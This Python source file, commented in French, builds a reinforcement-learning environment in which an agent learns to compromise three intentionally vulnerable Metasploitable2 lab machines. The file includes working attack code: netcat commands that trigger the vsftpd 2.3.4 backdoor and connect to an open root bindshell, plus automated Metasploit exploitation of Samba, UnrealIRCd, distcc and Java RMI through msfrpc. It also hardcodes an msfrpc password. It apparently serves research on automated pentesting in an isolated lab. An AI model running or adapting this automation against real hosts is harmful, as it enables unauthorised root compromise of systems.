"""
multi_host_lab.py — Environnement RL pentest MULTI-HOTES (labo reel Kali -> 3 Metasploitable2)

Objectif : un agent attaquant qui, sur un reseau interne de plusieurs
machines, DECOUVRE les hotes, SCANNE chacun, choisit le BON exploit
parmi plusieurs possibles, et obtient root sur TOUTES les cibles.

Reseau (labnet, isole) :
    Kali attaquant : 192.168.56.10
    Cibles (1 faille distincte par machine, isolee au pare-feu) :
        .11  -> vsftpd 2.3.4 backdoor   (port 21, shell sur 6200)
        .12  -> samba usermap_script    (ports 139/445)
        .13  -> ingreslock bindshell    (port 1524)

Ce fichier contient :
  - les constantes (hotes, ports, actions, recompenses)
  - RealMultiHostController : execute les actions sur le vrai labo (msfrpc + nmap + nc)
  - MockMultiHostController : simule le labo a l'identique, pour valider la logique
  - MultiHostEnv : l'environnement (reset / step / vecteur d'observation)
  - un main : --sim (test logique sur le mock) et --smoke (1 episode expert sur le vrai labo)

Aucune donnee inventee : la carte "hote -> faille" ci-dessous correspond
exactement a ce qui a ete verifie au nmap + exploite reellement.
"""

import argparse
import random
import subprocess
import time
import xml.etree.ElementTree as ET

# =====================================================================
#  CONSTANTES
# =====================================================================

KALI_LHOST = "192.168.56.10"
HOSTS = ["192.168.56.11", "192.168.56.12", "192.168.56.13"]
N_HOSTS = len(HOSTS)

# Ports surveilles par hote (ports declencheurs des 6 exploits connus).
# Chaque hote n'en expose qu'un (pare-feu), mais l'agent ne le sait pas :
# il doit scanner pour le decouvrir.
EXPLOIT_PORTS = [21, 139, 445, 1099, 1524, 3632, 6667]

ACCESS_NONE = 0
ACCESS_ROOT = 2  # sur ce labo, toutes les failles donnent directement root

# --- Operations par hote -------------------------------------------------
OPS = [
    "recon",       # 0  nmap du hote
    "vsftpd",      # 1  exploit unix/ftp/vsftpd_234_backdoor
    "unrealircd",  # 2  exploit unix/irc/unreal_ircd_3281_backdoor
    "distcc",      # 3  exploit unix/misc/distcc_exec
    "samba",       # 4  exploit multi/samba/usermap_script
    "javarmi",     # 5  exploit multi/misc/java_rmi_server
    "bindshell",   # 6  connexion directe au shell root 1524
    "check",       # 7  verifier l'acces obtenu
]
N_OPS = len(OPS)

# Actions globales (sans hote) + actions (hote, op)
A_NET_DISCOVERY = 0
A_END_EPISODE = 1
N_GLOBAL = 2
N_ACTIONS = N_GLOBAL + N_HOSTS * N_OPS  # 2 + 3*8 = 26


def make_action(host_idx, op_idx):
    """Index d'action pour (hote, operation)."""
    return N_GLOBAL + host_idx * N_OPS + op_idx


def parse_action(action):
    """(-> ('net'/'end', None, None) ou ('op', host_idx, op_name))."""
    if action == A_NET_DISCOVERY:
        return ("net", None, None)
    if action == A_END_EPISODE:
        return ("end", None, None)
    rel = action - N_GLOBAL
    host_idx = rel // N_OPS
    op_idx = rel % N_OPS
    return ("op", host_idx, OPS[op_idx])


# Port requis par chaque exploit (recon-gating : on ne tente l'exploit
# que si le scan a revele le port ouvert sur ce hote -> evite de perdre
# du temps reel sur des tentatives vouees a l'echec).
EXPLOIT_REQUIRED_PORT = {
    "vsftpd": 21,
    "unrealircd": 6667,
    "distcc": 3632,
    "samba": 139,
    "javarmi": 1099,
    "bindshell": 1524,
}

# Chemins des modules Metasploit (identiques au controleur mono-cible valide).
EXPLOIT_MODULE = {
    "vsftpd": "unix/ftp/vsftpd_234_backdoor",
    "unrealircd": "unix/irc/unreal_ircd_3281_backdoor",
    "distcc": "unix/misc/distcc_exec",
    "samba": "multi/samba/usermap_script",
    "javarmi": "multi/misc/java_rmi_server",
}

# --- Recompenses (coherentes avec le labo mono-cible) --------------------
REWARD_STEP_COST = -1
REWARD_NEW_INFO = 2        # decouverte d'un hote ou d'un port nouveau
REWARD_EXPLOIT_FAIL = -3
REWARD_ACCESS_ROOT = 50    # 1re fois root sur un hote
REWARD_EPISODE_SUCCESS = 100  # root sur les 3 hotes
MAX_STEPS_PER_EPISODE = 40

# Taille du vecteur d'observation par hote :
#   [host_up, <len(EXPLOIT_PORTS) flags>, access_level, session_active]
PER_HOST_OBS = 1 + len(EXPLOIT_PORTS) + 1 + 1
OBS_DIM = N_HOSTS * PER_HOST_OBS


# =====================================================================
#  ETAT PAR HOTE (partage entre controleur reel et mock)
# =====================================================================

class HostState:
    def __init__(self):
        self.up = False
        self.ports_open = {p: False for p in EXPLOIT_PORTS}  # connaissance de l'agent
        self.access = ACCESS_NONE
        self.session_id = None

    def obs(self):
        flags = [int(self.ports_open[p]) for p in EXPLOIT_PORTS]
        return [int(self.up), *flags, self.access, int(self.session_id is not None)]


# =====================================================================
#  CONTROLEUR REEL (sur Kali)
# =====================================================================

class RealMultiHostController:
    """Execute les actions sur le vrai labo. A instancier sur Kali."""

    def __init__(self, msf_password="labpass123", msf_port=55553):
        from pymetasploit3.msfrpc import MsfRpcClient
        self.client = MsfRpcClient(msf_password, port=msf_port, ssl=True)
        self.state = [HostState() for _ in range(N_HOSTS)]

    # --- decouverte reseau : balayage ping -------------------------------
    def net_discovery(self):
        found_new = False
        for i, ip in enumerate(HOSTS):
            r = subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                               capture_output=True, text=True, timeout=5)
            alive = (r.returncode == 0)
            if alive and not self.state[i].up:
                found_new = True
            self.state[i].up = alive
        return found_new

    # --- scan d'un hote --------------------------------------------------
    def recon(self, host_idx):
        ip = HOSTS[host_idx]
        xml_path = f"/tmp/rl_scan_{host_idx}.xml"
        ports = ",".join(str(p) for p in EXPLOIT_PORTS)
        r = subprocess.run(["nmap", "-sV", "-p", ports, "-oX", xml_path, ip],
                           capture_output=True, text=True, timeout=120)
        if r.returncode != 0:
            return False
        new_info = False
        tree = ET.parse(xml_path)
        for port_el in tree.findall(".//port"):
            pid = int(port_el.get("portid"))
            st = port_el.find("state")
            is_open = st is not None and st.get("state") == "open"
            if pid in self.state[host_idx].ports_open:
                if is_open and not self.state[host_idx].ports_open[pid]:
                    new_info = True
                self.state[host_idx].ports_open[pid] = is_open
        return new_info

    # --- exploits via console msf ---------------------------------------
    def _run_exploit(self, host_idx, module_path):
        ip = HOSTS[host_idx]
        before = set(self.client.sessions.list.keys())
        console = self.client.consoles.console()
        try:
            self._console_run(console, "use exploit/" + module_path)
            self._console_run(console, "set RHOSTS " + ip)
            self._console_run(console, "set LHOST " + KALI_LHOST)
            self._console_run(console, "run -z", wait=3)
        finally:
            try:
                self.client.consoles.destroy(console.cid)
            except Exception:
                pass
        for _ in range(20):
            new_ids = set(self.client.sessions.list.keys()) - before
            sid = self._session_for_host(new_ids, ip)
            if sid is not None:
                self.state[host_idx].session_id = sid
                self.state[host_idx].access = self._check_access(sid)
                return True
            time.sleep(1)
        return False

    def _session_for_host(self, new_ids, ip):
        """Associe une session fraiche a son hote (via session_host/tunnel_peer)."""
        for sid in sorted(new_ids):
            info = self.client.sessions.list.get(str(sid), {})
            blob = str(info.get("session_host", "")) + " " + str(info.get("tunnel_peer", ""))
            if ip in blob:
                return sid
        # fallback : une seule session fraiche -> on l'attribue
        if len(new_ids) == 1:
            return sorted(new_ids)[0]
        return None

    def _console_run(self, console, cmd, wait=1):
        console.write(cmd + chr(10))
        time.sleep(wait)
        out = ""
        for _ in range(30):
            r = console.read()
            out += r.get("data", "")
            if not r.get("busy", False):
                break
            time.sleep(1)
        return out

    def _check_access(self, sid):
        try:
            sess = self.client.sessions.session(sid)
            sess.write("id" + chr(10))
            time.sleep(1.5)
            out = sess.read()
            return ACCESS_ROOT if "uid=0" in out else ACCESS_NONE
        except Exception:
            return ACCESS_NONE

    def bindshell(self, host_idx):
        ip = HOSTS[host_idx]
        cmd = f"echo id | nc -w 3 {ip} 1524"
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        if "uid=0" in r.stdout:
            self.state[host_idx].access = ACCESS_ROOT
            self.state[host_idx].session_id = f"nc-{host_idx}"
            return True
        return False

    def exploit_vsftpd(self, host_idx):
        """Backdoor vsftpd 2.3.4 : un USER avec smiley ':)' ouvre un shell
        root sur le port 6200. Declenchement direct (fiable), sans payload msf
        (cmd/unix/interact n'existe plus dans cette version de msf)."""
        ip = HOSTS[host_idx]
        subprocess.run(r"printf 'USER x:)\r\nPASS x\r\n' | nc -w 3 " + ip + " 21",
                       shell=True, capture_output=True, text=True, timeout=10)
        time.sleep(2)
        r = subprocess.run("echo id | nc -w 5 " + ip + " 6200",
                           shell=True, capture_output=True, text=True, timeout=12)
        if "uid=0" in r.stdout:
            self.state[host_idx].access = ACCESS_ROOT
            self.state[host_idx].session_id = f"vsftpd-{host_idx}"
            return True
        return False

    def exploit(self, host_idx, op_name):
        if op_name == "bindshell":
            return self.bindshell(host_idx)
        if op_name == "vsftpd":
            return self.exploit_vsftpd(host_idx)
        module = EXPLOIT_MODULE.get(op_name)
        if module is None:
            return False
        return self._run_exploit(host_idx, module)

    def check(self, host_idx):
        return self.state[host_idx].access == ACCESS_ROOT

    def reset(self):
        # Soft-reset : tuer les sessions existantes, remettre l'etat agent a zero.
        try:
            for sid in list(self.client.sessions.list.keys()):
                try:
                    self.client.call("session.stop", [str(sid)])
                except Exception:
                    pass
        except Exception:
            pass
        time.sleep(1)
        self.state = [HostState() for _ in range(N_HOSTS)]


# =====================================================================
#  CONTROLEUR SIMULE (mock) — reproduit la realite verifiee, sans reseau
# =====================================================================

class MockMultiHostController:
    """Simule le labo (aucun reseau) pour valider la logique et entrainer vite.

    randomize=False : assignation fixe, identique au vrai labo verifie.
    randomize=True  : a chaque episode, on tire au hasard quelle machine
                      expose quelle faille (domain randomization). Oblige
                      l'agent a apprendre la regle generale "port -> exploit"
                      plutot que de memoriser "slot -> exploit" -> generalisation.
    """

    # (exploit gagnant, port ouvert) des 3 failles reellement exploitables
    VULNS = [("vsftpd", 21), ("samba", 139), ("bindshell", 1524)]
    # carte fixe, identique au vrai labo : hote -> (port, exploit)
    DEFAULT_TRUTH = {0: (21, "vsftpd"), 1: (139, "samba"), 2: (1524, "bindshell")}

    def __init__(self, randomize=False, seed=None):
        self.randomize = randomize
        self.rng = random.Random(seed)
        self.state = [HostState() for _ in range(N_HOSTS)]
        self.truth = dict(self.DEFAULT_TRUTH)

    def _assign(self):
        if self.randomize:
            vulns = self.VULNS[:]
            self.rng.shuffle(vulns)
            self.truth = {i: (vulns[i][1], vulns[i][0]) for i in range(N_HOSTS)}
        else:
            self.truth = dict(self.DEFAULT_TRUTH)

    def net_discovery(self):
        found_new = any(not self.state[i].up for i in range(N_HOSTS))
        for i in range(N_HOSTS):
            self.state[i].up = True
        return found_new

    def recon(self, host_idx):
        if not self.state[host_idx].up:
            return False  # on ne scanne rien d'utile sans decouverte prealable
        real_port, _ = self.truth[host_idx]
        new_info = not self.state[host_idx].ports_open[real_port]
        self.state[host_idx].ports_open[real_port] = True
        return new_info

    def exploit(self, host_idx, op_name):
        real_port, real_exploit = self.truth[host_idx]
        # il faut avoir decouvert le port (recon-gating) ET choisir le bon exploit
        if not self.state[host_idx].ports_open.get(EXPLOIT_REQUIRED_PORT.get(op_name), False):
            return False
        if op_name != real_exploit:
            return False
        self.state[host_idx].access = ACCESS_ROOT
        self.state[host_idx].session_id = f"mock-{host_idx}"
        return True

    def check(self, host_idx):
        return self.state[host_idx].access == ACCESS_ROOT

    def reset(self):
        self.state = [HostState() for _ in range(N_HOSTS)]
        self._assign()


# =====================================================================
#  ENVIRONNEMENT
# =====================================================================

class MultiHostEnv:
    def __init__(self, controller):
        self.ctrl = controller
        self.obs_dim = OBS_DIM
        self.n_actions = N_ACTIONS
        self.steps = 0
        self._rooted = [False] * N_HOSTS

    def _obs_vector(self):
        vec = []
        for h in self.ctrl.state:
            vec.extend(h.obs())
        return vec

    def reset(self):
        self.ctrl.reset()
        self.steps = 0
        self._rooted = [False] * N_HOSTS
        return self._obs_vector()

    def step(self, action):
        self.steps += 1
        reward = REWARD_STEP_COST
        kind, host_idx, op = parse_action(action)
        info = ""

        if kind == "net":
            if self.ctrl.net_discovery():
                reward += REWARD_NEW_INFO
            info = "net_discovery"

        elif kind == "end":
            info = "end_episode"
            return self._obs_vector(), reward, True, {"info": info, "steps": self.steps}

        elif kind == "op":
            if op == "recon":
                if self.ctrl.recon(host_idx):
                    reward += REWARD_NEW_INFO
                info = f"recon .{11+host_idx}"
            elif op == "check":
                self.ctrl.check(host_idx)
                info = f"check .{11+host_idx}"
            else:
                # tentative d'exploit : recon-gating cote agent
                req = EXPLOIT_REQUIRED_PORT.get(op)
                known_open = self.ctrl.state[host_idx].ports_open.get(req, False)
                if not known_open:
                    reward += REWARD_EXPLOIT_FAIL
                    info = f"{op} .{11+host_idx} (port {req} non decouvert)"
                else:
                    ok = self.ctrl.exploit(host_idx, op)
                    if ok and self.ctrl.state[host_idx].access == ACCESS_ROOT:
                        if not self._rooted[host_idx]:
                            self._rooted[host_idx] = True
                            reward += REWARD_ACCESS_ROOT
                        info = f"{op} .{11+host_idx} -> ROOT"
                    else:
                        reward += REWARD_EXPLOIT_FAIL
                        info = f"{op} .{11+host_idx} echec"

        # succes global : root sur les 3
        all_root = all(self.ctrl.state[i].access == ACCESS_ROOT for i in range(N_HOSTS))
        terminated = False
        if all_root:
            reward += REWARD_EPISODE_SUCCESS
            terminated = True
        truncated = self.steps >= MAX_STEPS_PER_EPISODE
        done = terminated or truncated
        return self._obs_vector(), reward, done, {"info": info, "steps": self.steps,
                                                  "all_root": all_root}


# =====================================================================
#  POLITIQUE EXPERTE (pour test logique et smoke-test reel)
# =====================================================================

# mapping expert hote -> op gagnante (connu de l'expert, PAS de l'agent)
EXPERT_WIN_OP = {0: "vsftpd", 1: "samba", 2: "bindshell"}


def expert_actions():
    """Sequence d'actions optimale : decouverte -> recon x3 -> exploit x3."""
    seq = [A_NET_DISCOVERY]
    for h in range(N_HOSTS):
        seq.append(make_action(h, OPS.index("recon")))
    for h in range(N_HOSTS):
        seq.append(make_action(h, OPS.index(EXPERT_WIN_OP[h])))
    return seq


# =====================================================================
#  MAIN
# =====================================================================

def run_episode(env, actions, verbose=True):
    env.reset()
    total = 0.0
    for a in actions:
        obs, r, done, info = env.step(a)
        total += r
        if verbose:
            print(f"  step {info['steps']:2d} | a={a:2d} | r={r:+4.0f} | {info['info']}")
        if done:
            break
    if verbose:
        print(f"  -> total={total:+.0f} | all_root={info.get('all_root')} | steps={info['steps']}")
    return total, info.get("all_root", False)


def sim_test():
    print("=== TEST LOGIQUE (mock, aucun reseau) ===")
    env = MultiHostEnv(MockMultiHostController())

    print("\n[1] Politique experte (doit reussir, root x3) :")
    total, ok = run_episode(env, expert_actions())
    assert ok, "ECHEC : l'expert n'obtient pas root sur les 3 hotes"
    assert total == (1*2 + 3*2 + 3*50 - 7*1 + 100), f"total inattendu: {total}"

    print("\n[2] Mauvais exploit partout (doit echouer, penalites) :")
    bad = [A_NET_DISCOVERY]
    for h in range(N_HOSTS):
        bad.append(make_action(h, OPS.index("recon")))
    for h in range(N_HOSTS):
        bad.append(make_action(h, OPS.index("distcc")))  # mauvais pour les 3
    total_bad, ok_bad = run_episode(env, bad)
    assert not ok_bad, "ERREUR : un mauvais exploit n'aurait pas du donner root"

    print("\n[3] Exploit avant recon (recon-gating, doit etre penalise) :")
    pregate = [A_NET_DISCOVERY, make_action(0, OPS.index("vsftpd"))]
    env.reset()
    env.step(pregate[0])
    _, r, _, info = env.step(pregate[1])
    assert r == REWARD_STEP_COST + REWARD_EXPLOIT_FAIL, f"gating KO: r={r}"
    print(f"  exploit sans recon -> r={r:+.0f} (penalise comme attendu)")

    print("\n[4] Coherence des dimensions :")
    print(f"  OBS_DIM={OBS_DIM}  N_ACTIONS={N_ACTIONS}  (hotes={N_HOSTS}, ops={N_OPS})")
    assert len(env.reset()) == OBS_DIM

    print("\nTOUS LES TESTS LOGIQUES PASSENT.")


def smoke_test():
    print("=== SMOKE-TEST REEL (expert, 1 episode sur le vrai labo) ===")
    print("Pre-requis : prepare_lab.sh deja lance (msfrpcd + pare-feux).")
    env = MultiHostEnv(RealMultiHostController())
    total, ok = run_episode(env, expert_actions())
    print(f"\nResultat reel : root sur les 3 = {ok} | reward total = {total:+.0f}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--sim", action="store_true", help="test logique sur le mock")
    ap.add_argument("--smoke", action="store_true", help="1 episode expert sur le vrai labo")
    args = ap.parse_args()
    if args.smoke:
        smoke_test()
    else:
        sim_test()
